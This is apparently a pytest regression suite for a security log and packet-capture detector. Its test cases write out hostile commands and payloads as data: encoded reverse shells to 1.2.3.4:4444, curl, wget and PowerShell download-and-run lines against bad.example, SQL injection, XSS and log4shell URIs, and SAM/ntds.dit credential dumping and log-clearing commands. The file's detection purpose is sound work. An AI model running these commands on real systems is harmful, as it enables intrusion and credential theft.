"""Accuracy regressions: attacks that must be caught, and ordinary activity that must stay quiet."""

import base64
import hashlib
import io
import json
import os
import re
import socket
import sys
from datetime import datetime, timedelta, timezone

import dpkt
import pytest

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, ROOT)
sys.path.insert(0, os.path.join(ROOT, "validation"))

import api_server  # noqa: E402
import extra_detectors  # noqa: E402
import test_harness as engine  # noqa: E402

BIG = 60 * 1024 * 1024
L = "\n".join


def run(tmp_path, name, content):
    path = tmp_path / name
    path.write_text(content + "\n", encoding="utf-8")
    records = list(engine.parse_log(str(path)))
    return records, engine.evaluate_rules(iter(records))


def kinds(alerts):
    return {a["detection_type"] for a in alerts}


def find(alerts, kind):
    return next(a for a in alerts if a["detection_type"] == kind)


def sshd(i, message, pid=None):
    return (
        f"Dec 23 10:{i // 60:02d}:{i % 60:02d} web01 sshd[{pid or 1000 + i}]: {message}"
    )


def failed(i, ip, user="root", pid=None):
    return sshd(i, f"Failed password for {user} from {ip} port {40000 + i} ssh2", pid)


def accepted(i, ip, user="root", pid=None):
    return sshd(i, f"Accepted password for {user} from {ip} port {40000 + i} ssh2", pid)


def get(uri, status=200):
    return f'203.0.113.9 - - [23/Dec/2026:10:00:00 +0000] "GET {uri} HTTP/1.1" {status} 512 "-" "Mozilla/5.0"'


def win(event, **data):
    body = "".join(f'<Data Name="{k}">{v}</Data>' for k, v in data.items())
    return (
        '<?xml version="1.0"?><Events><Event><System>'
        f'<EventID>{event}</EventID><TimeCreated SystemTime="2026-12-23T10:00:00Z"/><Computer>PC1</Computer>'
        f"</System><EventData>{body}</EventData></Event></Events>"
    )


# ── Logins ────────────────────────────────────────────────────────────────────


def test_modern_iso_syslog_brute_force_is_caught(tmp_path):
    lines = L(
        f"2026-12-23T10:00:{i:02d}.123456+00:00 web01 sshd[{i + 1}]: Failed password for root from 203.0.113.5 port {4000 + i} ssh2"
        for i in range(12)
    )
    assert "ssh_brute_force" in kinds(run(tmp_path, "auth.log", lines)[1])


def test_repeated_message_lines_count_every_failure(tmp_path):
    line = sshd(
        1,
        "message repeated 6 times: [ Failed password for root from 203.0.113.5 port 22 ssh2]",
    )
    assert "ssh_brute_force" in kinds(run(tmp_path, "auth.log", line)[1])


def test_pam_and_sshd_lines_for_one_attempt_count_once(tmp_path):
    lines = []
    for i in range(3):
        lines.append(
            sshd(
                i,
                "pam_unix(sshd:auth): authentication failure; logname= uid=0 rhost=203.0.113.5  user=root",
                500 + i,
            )
        )
        lines.append(failed(i, "203.0.113.5", pid=500 + i))
    assert run(tmp_path, "auth.log", L(lines))[1] == []


def test_invalid_user_probes_without_password_are_failures(tmp_path):
    lines = L(
        sshd(i, f"Invalid user u{i} from 203.0.113.5 port {4000 + i}") for i in range(6)
    )
    assert "ssh_brute_force" in kinds(run(tmp_path, "auth.log", lines)[1])


def test_client_trying_several_keys_is_not_a_compromise(tmp_path):
    lines = [
        sshd(
            i,
            "Failed publickey for ann from 203.0.113.8 port 4000 ssh2: RSA SHA256:x",
            77,
        )
        for i in range(6)
    ]
    lines.append(
        sshd(
            7,
            "Accepted publickey for ann from 203.0.113.8 port 4000 ssh2: ED25519 SHA256:y",
            77,
        )
    )
    assert run(tmp_path, "auth.log", L(lines))[1] == []


def test_small_spray_on_one_account_is_caught(tmp_path):
    assert "password_spray" in kinds(
        run(
            tmp_path, "auth.log", L(failed(i, f"198.51.100.{i + 1}") for i in range(6))
        )[1]
    )


def test_different_people_mistyping_is_not_a_spray(tmp_path):
    lines = []
    for i in range(12):
        lines += [
            failed(i * 2, f"10.0.0.{i + 1}", f"user{i}"),
            accepted(i * 2 + 1, f"10.0.0.{i + 1}", f"user{i}"),
        ]
    assert run(tmp_path, "auth.log", L(lines))[1] == []


def test_office_gateway_with_unrelated_typos_is_not_a_compromise(tmp_path):
    lines = [failed(i * 60, "203.0.113.40", f"user{i}") for i in range(5)] + [
        accepted(400, "203.0.113.40", "zoe")
    ]
    assert "compromised_login" not in kinds(run(tmp_path, "auth.log", L(lines))[1])


def test_failures_then_success_on_same_account_is_still_caught(tmp_path):
    lines = [failed(i, "203.0.113.5") for i in range(6)] + [accepted(9, "203.0.113.5")]
    assert "compromised_login" in kinds(run(tmp_path, "auth.log", L(lines))[1])


def test_windows_failures_are_not_called_ssh():
    records = [
        {
            "ts": str(1000 + i),
            "id.orig_h": "10.0.0.7",
            "auth_success": False,
            "service": "windows",
        }
        for i in range(6)
    ]
    assert kinds(engine.evaluate_rules(records)) == {"login_brute_force"}


def test_syslog_year_never_lands_in_the_future(tmp_path):
    soon = datetime.now(timezone.utc) + timedelta(days=40)
    line = f"{soon:%b} {soon.day:2d} 10:00:00 web01 sshd[1]: Failed password for root from 203.0.113.5 port 1 ssh2"
    # 40 days ahead without a year means last year's log, whichever year it is written in.
    ts = float(run(tmp_path, "auth.log", line)[0][0]["ts"])
    assert ts < datetime.now(timezone.utc).timestamp()


# ── Windows and sudo noise ────────────────────────────────────────────────────


def test_ordinary_admin_logon_is_not_privilege_escalation(tmp_path):
    assert run(tmp_path, "e.xml", win(4672, SubjectUserName="SYSTEM"))[1] == []


def test_added_to_administrators_is_caught(tmp_path):
    xml = win(
        4732, SubjectUserName="bob", MemberName="eve", TargetUserName="Administrators"
    )
    assert "privilege_escalation" in kinds(run(tmp_path, "e.xml", xml)[1])


def test_added_to_plain_users_group_is_quiet(tmp_path):
    xml = win(4732, SubjectUserName="bob", MemberName="eve", TargetUserName="Users")
    assert run(tmp_path, "e.xml", xml)[1] == []


@pytest.mark.parametrize(
    "command,severity", [("/usr/bin/apt update", "low"), ("/bin/bash", "medium")]
)
def test_routine_sudo_is_low_and_root_shell_is_medium(tmp_path, command, severity):
    line = f"Dec 23 10:00:00 h1 sudo:   ann : TTY=pts/0 ; PWD=/home ; USER=root ; COMMAND={command}"
    alert = find(run(tmp_path, "auth.log", line)[1], "privilege_escalation")
    extra_detectors.describe(alert)
    assert alert["severity"] == severity


def test_system_log_service_install_keeps_its_path(tmp_path):
    records, _ = run(
        tmp_path, "e.xml", win(7045, ServiceName="x", ImagePath="C:\\t\\x.exe")
    )
    assert records[0]["service_path"] == "C:\\t\\x.exe"


def test_sysmon_process_commands_are_checked(tmp_path):
    xml = win(
        1,
        Image="C:\\t\\m.exe",
        CommandLine="m.exe sekurlsa::logonpasswords",
        User="PC1\\bob",
    )
    assert "credential_dumping" in kinds(run(tmp_path, "e.xml", xml)[1])


# ── Web attacks ───────────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "uri,kind",
    [
        ("/i?id=1%20UN/**/ION%20SEL/**/ECT%201", "sql_injection"),
        ("/i?id=1%20/*!50000UNION*/%20/*!50000SELECT*/%201", "sql_injection"),
        ("/i?u=a'%20or%20'a'='a", "sql_injection"),
        ("/i?id=1%20or%201=1", "sql_injection"),
        ("/i?id=1;select%20pg_sleep(5)", "sql_injection"),
        ("/f?p=....//....//etc/hosts", "path_traversal"),
        ("/f?p=php://filter/convert.base64-encode/resource=index", "path_traversal"),
        ("/s?q=%3Csvg/onload=alert(1)%3E", "xss"),
        (
            "/?x=$%7B$%7B::-j%7D$%7B::-n%7D$%7B::-d%7D$%7B::-i%7D:ldap://bad.example/a%7D",
            "log4shell",
        ),
        ("/?x=$%7B$%7Blower:j%7Dndi:ldap://bad.example/a%7D", "log4shell"),
    ],
)
def test_disguised_web_attacks_are_caught(tmp_path, uri, kind):
    assert kind in kinds(run(tmp_path, "access.log", get(uri))[1])


@pytest.mark.parametrize(
    "uri",
    [
        "/wiki/Mimikatz",
        "/blog/how-to-select-a-union",
        "/shop?color=red+or+blue&size=1",
        "/docs/sleep(8)-hours",
        "/a/../b.css",
    ],
)
def test_ordinary_web_requests_are_quiet(tmp_path, uri):
    assert run(tmp_path, "access.log", get(uri))[1] == []


@pytest.mark.parametrize(
    "line",
    [
        "app started, retry sleep(10) before reconnect",
        "gcc -c ../../src/main.c -o main.o",
        "usermod updated /etc/passwd for ann",
    ],
)
def test_ordinary_text_is_not_a_web_attack(tmp_path, line):
    assert run(tmp_path, "notes.txt", line)[1] == []


# ── Commands ──────────────────────────────────────────────────────────────────

B64_SHELL = base64.b64encode(b"bash -i >& /dev/tcp/1.2.3.4/4444").decode()
PS_SHELL = base64.b64encode(
    "IEX (New-Object Net.WebClient).DownloadString('http://bad.example/a')".encode(
        "utf-16le"
    )
).decode()


@pytest.mark.parametrize(
    "command,kind",
    [
        (f"echo {B64_SHELL} | base64 -d | bash", "reverse_shell"),
        (f"echo {B64_SHELL} | base64 -d | bash", "encoded_shell"),
        (f"powershell -EncodedCommand {PS_SHELL}", "download_execute"),
        (f"pwsh -enco {PS_SHELL}", "encoded_powershell"),
        ("bash <(curl -s http://bad.example/i.sh)", "download_execute"),
        ('sh -c "$(wget -qO- http://bad.example/i.sh)"', "download_execute"),
        (
            "certutil -urlcache -split -f http://bad.example/a.exe a.exe",
            "download_execute",
        ),
        (
            "python3 -c 'import socket,os;s=socket.socket();s.connect((\"1.2.3.4\",4444));os.dup2(s.fileno(),0)'",
            "reverse_shell",
        ),
        ("socat tcp:1.2.3.4:4444 exec:/bin/sh", "reverse_shell"),
        ("ncat 1.2.3.4 4444 -e /bin/bash", "reverse_shell"),
        ("reg save HKLM\\SAM sam.hive", "credential_dumping"),
    ],
)
def test_hostile_commands_are_caught(tmp_path, command, kind):
    assert kind in kinds(run(tmp_path, "history.txt", command)[1])


@pytest.mark.parametrize(
    "command",
    [
        "echo aGVsbG8gd29ybGQgdGhpcyBpcyBmaW5l | base64 -d > note.txt",
        "curl -o a.tar.gz https://example.com/a.tar.gz",
        "powershell -ExecutionPolicy Bypass -File C:\\scripts\\backup-the-database.ps1",
        'python3 -c "print(1)"',
    ],
)
def test_ordinary_commands_are_quiet(tmp_path, command):
    assert run(tmp_path, "history.txt", command)[1] == []


def test_attack_text_inside_syslog_is_checked(tmp_path):
    lines = L(
        [
            sshd(0, "Server listening on 0.0.0.0 port 22."),
            "Dec 23 10:00:01 web01 CRON[9]: (root) CMD (bash -i >& /dev/tcp/203.0.113.7/4444 0>&1)",
        ]
    )
    assert "reverse_shell" in kinds(run(tmp_path, "syslog.log", lines)[1])


# ── Formats ───────────────────────────────────────────────────────────────────


def test_common_csv_column_names_are_understood(tmp_path):
    rows = ["timestamp,src_ip,dst_ip,action,user"] + [
        f"2026-12-23 10:00:{i:02d},203.0.113.5,10.0.0.2,login failed,root"
        for i in range(8)
    ]
    alerts = run(tmp_path, "export.csv", L(rows))[1]
    assert find(alerts, "login_brute_force")["source_ip"] == "203.0.113.5"


def test_csv_with_byte_order_mark(tmp_path):
    rows = ["\ufeffts,id.orig_h,auth_success"] + [
        f"{1000 + i},203.0.113.5,false" for i in range(6)
    ]
    records, _ = run(tmp_path, "x.csv", L(rows))
    assert records[0]["ts"] == "1000"


def test_json_object_wrapping_a_list_of_events(tmp_path):
    body = json.dumps(
        {
            "events": [
                {"ts": 1000 + i, "id.orig_h": "203.0.113.5", "auth_success": False}
                for i in range(6)
            ]
        },
        indent=1,
    )
    assert "ssh_brute_force" in kinds(run(tmp_path, "x.json", body)[1])


def test_zeek_unset_error_field_is_not_an_error(tmp_path):
    rows = ["#fields\tts\tid.orig_h\terror"] + [
        f"{1000 + i}\t10.0.0.1\t-" for i in range(9)
    ]
    assert run(tmp_path, "x.log", L(rows))[1] == []


def test_zeek_dns_tunnelling_without_service_column(tmp_path):
    rows = ["#fields\tts\tid.orig_h\tid.resp_h\tquery\trcode_name"]
    rows += [
        f"{1000 + i}\t10.0.0.9\t10.0.0.1\t{hashlib.sha256(str(i).encode()).hexdigest()[:40]}.t.bad.example\tNOERROR"
        for i in range(20)
    ]
    assert "dns_tunneling" in kinds(run(tmp_path, "dns.log", L(rows))[1])


def test_reverse_lookups_are_not_dns_attacks():
    events = [
        {
            "ts": 1000 + i,
            "id.orig_h": "10.0.0.9",
            "service": "dns",
            "rcode_name": "NXDOMAIN",
            "query": ".".join(f"{i * 7919 + 0x1234567890ABCDEF1234567890ABCDEF:032x}")
            + ".ip6.arpa",
        }
        for i in range(30)
    ]
    assert engine.evaluate_rules(events) == []


def test_suricata_ssh_sessions_are_not_login_results(tmp_path):
    lines = L(
        json.dumps(
            {
                "timestamp": f"2026-12-23T10:00:0{i}+0000",
                "event_type": "ssh",
                "src_ip": "10.0.0.3",
                "dest_ip": "10.0.0.1",
                "ssh": {"client": {}},
            }
        )
        for i in range(8)
    )
    assert run(tmp_path, "eve.json", lines)[1] == []


def test_suricata_high_priority_alert_is_reported(tmp_path):
    line = json.dumps(
        {
            "timestamp": "2026-12-23T10:00:00+0000",
            "event_type": "alert",
            "src_ip": "10.0.0.3",
            "dest_ip": "203.0.113.1",
            "alert": {"signature": "ET MALWARE Example CnC Checkin", "severity": 1},
        }
    )
    alert = find(run(tmp_path, "eve.json", line)[1], "ids_alert")
    extra_detectors.describe(alert)
    assert alert["severity"] == "high"


def test_malware_column_from_an_antivirus_export(tmp_path):
    alerts = run(
        tmp_path,
        "av.csv",
        "ts,src_ip,malware\n1000,10.0.0.4,Emotet\n1001,10.0.0.5,none",
    )[1]
    assert [(a["source_ip"], a["detection_type"]) for a in alerts] == [
        ("10.0.0.4", "malware_beacon")
    ]


# ── One host, several problems ────────────────────────────────────────────────


def test_each_attack_type_from_one_source_gets_its_own_alert():
    events = [
        {"ts": 1000 + i, "id.orig_h": "203.0.113.5", "auth_success": False}
        for i in range(8)
    ]
    events += [
        {"ts": 2000 + i, "id.orig_h": "203.0.113.5", "status_code": 404, "uri": f"/{i}"}
        for i in range(20)
    ]
    alerts = engine.evaluate_rules(events)
    assert {(a["detection_type"], a["event_count"]) for a in alerts} == {
        ("ssh_brute_force", 8),
        ("http_error", 20),
    }
    assert all("auth_success" in r for r in find(alerts, "ssh_brute_force")["raw_logs"])


def test_unrelated_small_errors_do_not_add_up_to_an_alert():
    events = [
        {
            "ts": 1000 + i,
            "id.orig_h": "10.0.0.5",
            "rcode_name": "NXDOMAIN",
            "query": f"a{i}.example",
        }
        for i in range(3)
    ]
    events += [
        {"ts": 2000 + i, "id.orig_h": "10.0.0.5", "status_code": 404} for i in range(3)
    ]
    assert engine.evaluate_rules(events) == []


@pytest.mark.parametrize(
    "src,dst,extra",
    [
        ("142.250.1.1", "10.0.0.4", {}),  # someone downloading
        (
            "10.0.0.4",
            "142.250.1.1",
            {"from_server": True},
        ),  # a web server doing its job
        ("10.0.0.4", "10.0.0.8", {}),  # an internal backup
    ],
)
def test_ordinary_large_transfers_are_not_exfiltration(src, dst, extra):
    assert (
        engine.evaluate_rules(
            [
                {
                    "ts": 1000,
                    "id.orig_h": src,
                    "id.resp_h": dst,
                    "payload_bytes": BIG,
                    **extra,
                }
            ]
        )
        == []
    )


def test_exfiltration_names_the_destination():
    alert = engine.evaluate_rules(
        [
            {
                "ts": 1000,
                "id.orig_h": "10.0.0.4",
                "id.resp_h": "142.250.1.1",
                "payload_bytes": BIG,
            }
        ]
    )[0]
    assert (alert["detection_type"], alert["dest_ip"]) == (
        "data_exfiltration",
        "142.250.1.1",
    )


def test_zeek_connection_log_exfiltration():
    row = {
        "ts": 1000,
        "id.orig_h": "10.0.0.4",
        "id.resp_h": "142.250.1.1",
        "conn_state": "SF",
        "orig_bytes": str(BIG),
    }
    assert kinds(engine.evaluate_rules([row])) == {"data_exfiltration"}


def test_zeek_connection_log_port_scan():
    rows = [
        {
            "ts": 1000 + i,
            "id.orig_h": "10.0.0.4",
            "id.resp_h": "10.0.0.9",
            "id.resp_p": str(i),
            "conn_state": "REJ",
        }
        for i in range(30)
    ]
    assert kinds(engine.evaluate_rules(rows)) == {"port_scan"}


def test_three_admins_connecting_once_is_not_a_distributed_attack():
    events = [
        {
            "ts": 1000 + i,
            "id.orig_h": f"10.0.0.{i + 1}",
            "id.resp_h": "10.0.0.200",
            "id.resp_p": 22,
            "pcap_event": "syn",
            "auth_success": False,
        }
        for i in range(3)
    ]
    assert engine.evaluate_rules(events) == []


# ── Reporting ─────────────────────────────────────────────────────────────────


def test_every_check_name_matches_the_alert_label():
    names = {row["name"] for row in extra_detectors.check_catalogue()}
    assert set(engine.DETECTION_LABELS.values()) <= names


def test_catalogue_rows_carry_the_detection_id():
    assert {row.get("id") for row in extra_detectors.check_catalogue()} >= set(
        engine.DETECTION_LABELS
    )


def test_summary_only_says_windows_when_it_is_windows():
    linux = [
        {
            "ts": 1000 + i,
            "id.orig_h": "10.0.0.5",
            "auth_success": False,
            "service": "ssh",
        }
        for i in range(6)
    ]
    assert (
        "Windows"
        not in engine.evaluate_rules(linux)[0]["dynamic_context"]["Executive Summary"]
    )


def test_attacker_and_victim_are_not_swapped_for_inbound_attacks(tmp_path):
    alert = find(
        run(tmp_path, "auth.log", L(failed(i, "203.0.113.5") for i in range(8)))[1],
        "ssh_brute_force",
    )
    extra_detectors.describe(alert)
    assert alert["attacker"] == {"ip": "203.0.113.5"}
    assert alert["victim"] == {"host": "web01", "user": "root"}


def test_infected_host_is_the_victim():
    alert = engine.evaluate_rules(
        [
            {
                "ts": 1000,
                "id.orig_h": "10.0.0.6",
                "id.resp_h": "203.0.113.9",
                "pcap_event": "malware_beacon",
                "malware_name": "STRRAT",
            }
        ]
    )[0]
    extra_detectors.describe(alert)
    assert alert["victim"]["ip"] == "10.0.0.6"


def test_otx_uses_the_ipv6_endpoint(monkeypatch):
    seen = []

    def fake(req, timeout):
        seen.append(req.full_url)
        return io.BytesIO(b'{"pulse_info": {"count": 0}}')

    monkeypatch.setattr(engine.urllib.request, "urlopen", fake)
    engine._check_otx("2001:4860:4860::8888")
    assert "/IPv6/" in seen[0]


# ── Packet captures and API ───────────────────────────────────────────────────


@pytest.fixture
def client(monkeypatch, tmp_path):
    monkeypatch.setattr(api_server, "API_KEY", None)
    monkeypatch.setattr(api_server, "REPORTS_DIR", str(tmp_path))
    api_server.upload_rates.clear()
    yield api_server.app.test_client()
    api_server.upload_rates.clear()


def frame(src, dst, sport, dport, data=b"", flags=dpkt.tcp.TH_ACK, seq=1):
    tcp = dpkt.tcp.TCP(sport=sport, dport=dport, flags=flags, seq=seq, data=data)
    ip = dpkt.ip.IP(src=socket.inet_aton(src), dst=socket.inet_aton(dst), p=6, data=tcp)
    ip.len = len(ip)
    return bytes(
        dpkt.ethernet.Ethernet(
            src=b"\x02" + socket.inet_aton(src) + b"\x01", dst=b"\x02" * 6, data=ip
        )
    )


def syns(count):
    return [
        frame("10.0.0.5", "10.0.0.9", 5000 + i, 80, flags=dpkt.tcp.TH_SYN)
        for i in range(count)
    ]


def pcap(frames, linktype=1):
    buf = io.BytesIO()
    writer = dpkt.pcap.Writer(buf, linktype=linktype)
    for i, item in enumerate(frames):
        writer.writepkt(item, ts=1766000000.0 + i)
    return buf.getvalue()


def extract(tmp_path, frames):
    src, out = tmp_path / "c.pcap", tmp_path / "o.jsonl"
    src.write_bytes(pcap(frames))
    stats = api_server.extract_pcap_to_jsonl(str(src), str(out))
    return stats, [
        json.loads(line) for line in out.read_text(encoding="utf-8").splitlines()
    ]


def upload(client, body, name):
    return client.post("/upload", data={"file": (io.BytesIO(body), name)})


def test_health_endpoint_needs_no_key(client, monkeypatch):
    monkeypatch.setattr(api_server, "API_KEY", "k")
    assert client.get("/health").status_code == 200


@pytest.mark.parametrize(
    "body", [pcap([b"abcd"], linktype=105), b"not a capture at all, just text"]
)
def test_unreadable_captures_get_a_clear_400(client, body):
    res = upload(client, body, "wifi.pcap")
    assert res.status_code == 400
    assert "capture" in res.json["error"].lower()


def test_unexpected_errors_do_not_leak_details(client, monkeypatch):
    def boom(*_a, **_k):
        raise RuntimeError("/secret/server/path")

    monkeypatch.setattr(api_server.subprocess, "run", boom)
    res = upload(client, b'{"ts":1}', "a.json")
    assert res.status_code == 500 and "secret" not in res.get_data(as_text=True)


def test_truncated_capture_is_analysed_and_marked_incomplete(client):
    res = upload(
        client, pcap(syns(4))[:-62], "cut.pcap"
    )  # cuts into the last packet's own header
    assert res.status_code == 200
    assert res.json["coverage"]["truncated"] is True


def test_unreadable_packets_are_counted_in_coverage(client):
    cov = upload(client, pcap(syns(4) + [b"\x01"]), "c.pcap").json["coverage"]
    assert (cov["read"], cov["used"]) == (5, 4)


def test_retransmitted_syn_counts_once(tmp_path):
    syn = frame("10.0.0.5", "10.0.0.9", 5000, 22, flags=dpkt.tcp.TH_SYN, seq=7)
    assert extract(tmp_path, [syn] * 6)[0]["tcp_connections"] == 1


def test_http_status_is_read_from_a_partial_response(tmp_path):
    reply = b"HTTP/1.1 404 Not Found\r\nContent-Length: 90000\r\n\r\n<html>"
    _, records = extract(tmp_path, [frame("10.0.0.9", "10.0.0.5", 80, 5000, reply)])
    assert [r["status_code"] for r in records if "status_code" in r] == [404]


@pytest.mark.parametrize(
    "packet",
    [
        frame("10.0.0.9", "10.0.0.5", 80, 5000, b"<p>All about Emotet and Warzone</p>"),
        frame(
            "10.0.0.5",
            "10.0.0.9",
            5000,
            80,
            b"GET /wiki/Emotet HTTP/1.1\r\nHost: example.com\r\n\r\n",
        ),
    ],
)
def test_reading_about_malware_is_not_malware(tmp_path, packet):
    assert [
        r
        for r in extract(tmp_path, [packet])[1]
        if r.get("pcap_event") == "malware_beacon"
    ] == []


def test_malware_agent_header_over_http_is_caught(tmp_path):
    packet = frame(
        "10.0.0.5",
        "203.0.113.9",
        5000,
        443,
        b"POST http://x/fakeurl.htm HTTP/1.1\r\nUser-Agent: NetSupport Manager/1.3\r\n\r\n",
    )
    assert any(
        r.get("malware_name") == "NetSupport RAT"
        for r in extract(tmp_path, [packet])[1]
    )


def test_command_server_on_a_high_port_is_not_taken_for_the_victim(tmp_path):
    _, records = extract(
        tmp_path,
        [
            frame("10.0.0.5", "203.0.113.9", 50000, 12132, flags=dpkt.tcp.TH_SYN),
            frame("203.0.113.9", "10.0.0.5", 12132, 50000, b"x|STRRAT|cmd"),
        ],
    )
    beacon = next(r for r in records if r.get("pcap_event") == "malware_beacon")
    assert (beacon["id.orig_h"], beacon["id.resp_h"], beacon["id.resp_p"]) == (
        "10.0.0.5",
        "203.0.113.9",
        12132,
    )


# ── Deployment files ──────────────────────────────────────────────────────────


def read(*parts):
    with open(os.path.join(ROOT, *parts), encoding="utf-8") as f:
        return f.read()


def test_gunicorn_waits_longer_than_the_analysis_limit():
    assert re.search(r"gunicorn .*--timeout", read("run_prod.sh"))


def test_api_key_is_never_built_into_the_dashboard():
    assert "VITE_API_KEY" not in read("docker-compose.yml")
    assert "VITE_API_KEY" not in read("dashboard", "Dockerfile")


def test_compose_does_not_mount_a_single_file():
    assert ".json:/app" not in read("docker-compose.yml")


def test_render_checks_a_route_that_exists():
    assert "healthCheckPath: /health" in read("render.yaml")


# ── Learned from public recordings of real attacks ────────────────────────────


def win_json(event, **data):
    """One event as log shippers such as NXLog export it: every field at the top level."""
    base = {
        "EventID": event,
        "Channel": "Security",
        "SourceName": "Microsoft-Windows-Security-Auditing",
        "Hostname": "ws5.corp.local",
        "@timestamp": "2026-12-23T10:00:00.000Z",
    }
    return json.dumps({**base, **data})


SAM_COPY = r"esentutl.exe /y /vss C:\windows/system32/config/SAM /d C:\ProgramData\SAM"


@pytest.mark.parametrize(
    "line",
    [
        win_json(4688, SubjectUserName="ana", NewProcessName="C:\\x.exe", CommandLine=SAM_COPY),
        json.dumps(
            {
                "@timestamp": "2026-12-23T10:00:00Z",
                "winlog": {
                    "event_id": 4688,
                    "computer_name": "ws5",
                    "event_data": {"SubjectUserName": "ana", "NewProcessName": "x", "CommandLine": SAM_COPY},
                },
            }
        ),
        json.dumps(
            {
                "Event": {
                    "System": {
                        "EventID": {"#text": 4688},
                        "Computer": "ws5",
                        "TimeCreated": {"#attributes": {"SystemTime": "2026-12-23T10:00:00Z"}},
                    },
                    "EventData": {"SubjectUserName": "ana", "NewProcessName": "x", "CommandLine": SAM_COPY},
                }
            }
        ),
    ],
    ids=["flat", "winlogbeat", "evtx_dump"],
)
def test_windows_events_exported_as_json_are_understood(tmp_path, line):
    alert = find(run(tmp_path, "w.json", line + "\n" + line)[1], "credential_dumping")
    assert alert["source_ip"] == "ana"
    extra_detectors.describe(alert)
    assert alert["victim"]["host"].startswith("ws5")


def test_windows_json_failed_logins_are_counted(tmp_path):
    lines = L(win_json(4625, IpAddress="203.0.113.7", TargetUserName="admin") for _ in range(6))
    assert find(run(tmp_path, "w.json", lines)[1], "login_brute_force")["source_ip"] == "203.0.113.7"


def lsass(image, access):
    return win_json(
        10,
        Channel="Microsoft-Windows-Sysmon/Operational",
        SourceName="Microsoft-Windows-Sysmon",
        SourceImage=image,
        TargetImage="C:\\Windows\\system32\\lsass.exe",
        GrantedAccess=access,
    )


def test_a_program_reading_lsass_memory_is_caught(tmp_path):
    text = lsass("C:\\Users\\ana\\tool.exe", "0x1010")
    assert kinds(run(tmp_path, "s.json", text + "\n" + text)[1]) == {"lsass_access"}


@pytest.mark.parametrize(
    "image,access",
    [
        ("C:\\Windows\\System32\\VBoxService.exe", "0x1400"),
        ("C:\\windows\\system32\\svchost.exe", "0x1000"),
        ("C:\\Windows\\system32\\csrss.exe", "0x1fffff"),
        ("C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe", "0x1410"),
    ],
)
def test_ordinary_lsass_queries_stay_quiet(tmp_path, image, access):
    text = lsass(image, access)
    assert run(tmp_path, "s.json", text + "\n" + text)[1] == []


@pytest.mark.parametrize(
    "command,expected",
    [
        ("Outflank-Dumpert.exe", "credential_dumping"),
        ('"C:\\windows\\system32\\reg.exe" save HKLM\\sam sam', "credential_dumping"),
        ('"C:\\Windows\\System32\\wevtutil.exe" cl Security', "logging_disabled"),
        ('"C:\\Windows\\System32\\net.exe" user /add eve x', "account_created"),
        (r"cmd /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\windows\ntds.dit c:\t", "credential_dumping"),
        ("auditpol.exe /clear /y", "logging_disabled"),
        ('auditpol.exe /set /category:"Account Logon" /success:disable', "logging_disabled"),
        ("wevtutil cl Security", "logging_disabled"),
        ("powershell Set-MpPreference -DisableRealtimeMonitoring $true", "logging_disabled"),
        ("net user /add backdoor Passw0rd1", "account_created"),
        ("C:\\windows\\system32\\net1 user eve Passw0rd1 /add", "account_created"),
        ('WMIC.exe /node:WS6 process call create "notepad"', "remote_execution"),
        (r"psexec.exe \\ws6 -s cmd.exe", "remote_execution"),
    ],
)
def test_attack_commands_seen_in_real_recordings(tmp_path, command, expected):
    line = win_json(4688, SubjectUserName="ana", NewProcessName="C:\\x.exe", CommandLine=command)
    assert expected in kinds(run(tmp_path, "w.json", line + "\n" + line)[1])


@pytest.mark.parametrize(
    "command",
    [
        "auditpol.exe /get /category:*",
        "net user ana",
        "net use Z: \\\\server\\share",
        "wevtutil qe Security /c:5",
        "wmic os get caption",
        "esentutl /d C:\\data\\mail.edb",
        "schtasks /create /tn Backup /tr backup.cmd /sc daily",
    ],
)
def test_ordinary_admin_commands_stay_quiet(tmp_path, command):
    line = win_json(4688, SubjectUserName="ana", NewProcessName="C:\\x.exe", CommandLine=command)
    assert run(tmp_path, "w.json", line + "\n" + line)[1] == []


def test_ordinary_windows_events_count_as_read(tmp_path, caplog):
    lines = L(win(n).replace('<?xml version="1.0"?><Events>', "").replace("</Events>", "") for n in (4634, 5156, 7036))
    with caplog.at_level("INFO"):
        assert run(tmp_path, "e.xml", f"<Events>{lines}</Events>")[1] == []
    assert "Parsed 3/3 usable records" in caplog.text


def test_apache_error_log_is_read(tmp_path):
    lines = L(
        f"[Sun Dec 04 04:47:{i:02d} 2005] [error] [client 203.0.113.9] user admin: authentication failure for \"/a\": Password Mismatch"
        for i in range(8)
    )
    records, alerts = run(tmp_path, "error.log", lines)
    assert len(records) == 8
    alert = find(alerts, "login_brute_force")
    assert alert["source_ip"] == "203.0.113.9" and alert["window_start"].startswith("2005-12-04T04:47:00")


def test_apache_24_error_log_attack_is_dated(tmp_path):
    line = "[Wed Dec 23 10:00:00.123456 2026] [core:error] [pid 9] [client 203.0.113.9:4000] AH00126: Invalid URI in request GET /../../../../etc/passwd HTTP/1.1"
    alert = find(run(tmp_path, "error.log", line)[1], "path_traversal")
    assert alert["window_start"].startswith("2026-12-23T10:00:00")


def ftp_capture(replies, start=1766484000):
    """Each reply is one FTP login: connect, USER, PASS, then the server's answer."""
    packets = []
    for i, reply in enumerate(replies):
        port, when = 50000 + i, start + i * 2
        client, server = ("10.0.0.9", port), ("10.0.0.2", 21)
        packets.append((when, client, server, b"", dpkt.tcp.TH_SYN))
        for step, (src, dst, data) in enumerate(
            [
                (client, server, b"USER ana\r\n"),
                (server, client, b"331 Password required\r\n"),
                (client, server, b"PASS x\r\n"),
                (server, client, reply),
            ]
        ):
            packets.append((when + 0.1 * (step + 1), src, dst, data, dpkt.tcp.TH_ACK))
    return raw_capture(packets)


def raw_capture(packets):
    out = io.BytesIO()
    writer = dpkt.pcap.Writer(out)
    for when, (src, sport), (dst, dport), data, flags in packets:
        tcp = dpkt.tcp.TCP(sport=sport, dport=dport, flags=flags, seq=int(when * 10) % 2**32, data=data)
        ip = dpkt.ip.IP(src=socket.inet_aton(src), dst=socket.inet_aton(dst), p=6, ttl=64, data=tcp)
        ip.len = len(ip)
        writer.writepkt(bytes(dpkt.ethernet.Ethernet(src=b"\2" * 6, dst=b"\4" * 6, data=ip)), when)
    return out.getvalue()


def capture_kinds(tmp_path, data):
    source, extracted = tmp_path / "c.pcap", tmp_path / "c.jsonl"
    source.write_bytes(data)
    api_server.extract_pcap_to_jsonl(str(source), str(extracted))
    return kinds(engine.evaluate_rules(engine.parse_log(str(extracted)), threshold=5))


def test_ftp_password_guessing_in_a_capture_is_caught(tmp_path):
